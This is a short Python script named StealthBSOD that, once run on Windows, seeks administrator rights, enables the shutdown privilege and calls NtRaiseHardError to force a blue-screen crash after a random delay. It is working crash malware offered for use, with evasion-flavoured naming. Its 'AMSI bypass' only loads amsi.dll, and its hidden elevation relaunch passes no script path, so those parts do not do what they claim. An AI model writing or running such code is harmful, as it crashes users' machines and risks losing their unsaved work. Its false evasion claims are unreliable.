import ctypes
from ctypes import wintypes
import sys
import time
import random

class StealthBSOD:
    def __init__(self):
        self._amsi_bypass()
    
    def _amsi_bypass(self):
        try:
            ctypes.windll.kernel32.LoadLibraryW("amsi.dll")
        except: pass
    
    def execute(self):
        ntdll = ctypes.windll.ntdll
        ntdll.RtlAdjustPrivilege(19, True, False, None)
        time.sleep(random.uniform(1,2))
        response = wintypes.ULONG()
        ntdll.NtRaiseHardError(0xC0000420, 0, 0, 0, 6, ctypes.byref(response))

if __name__ == "__main__":
    if ctypes.windll.shell32.IsUserAnAdmin() == 0:
        ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, "", None, 0)
        sys.exit()
    StealthBSOD().execute()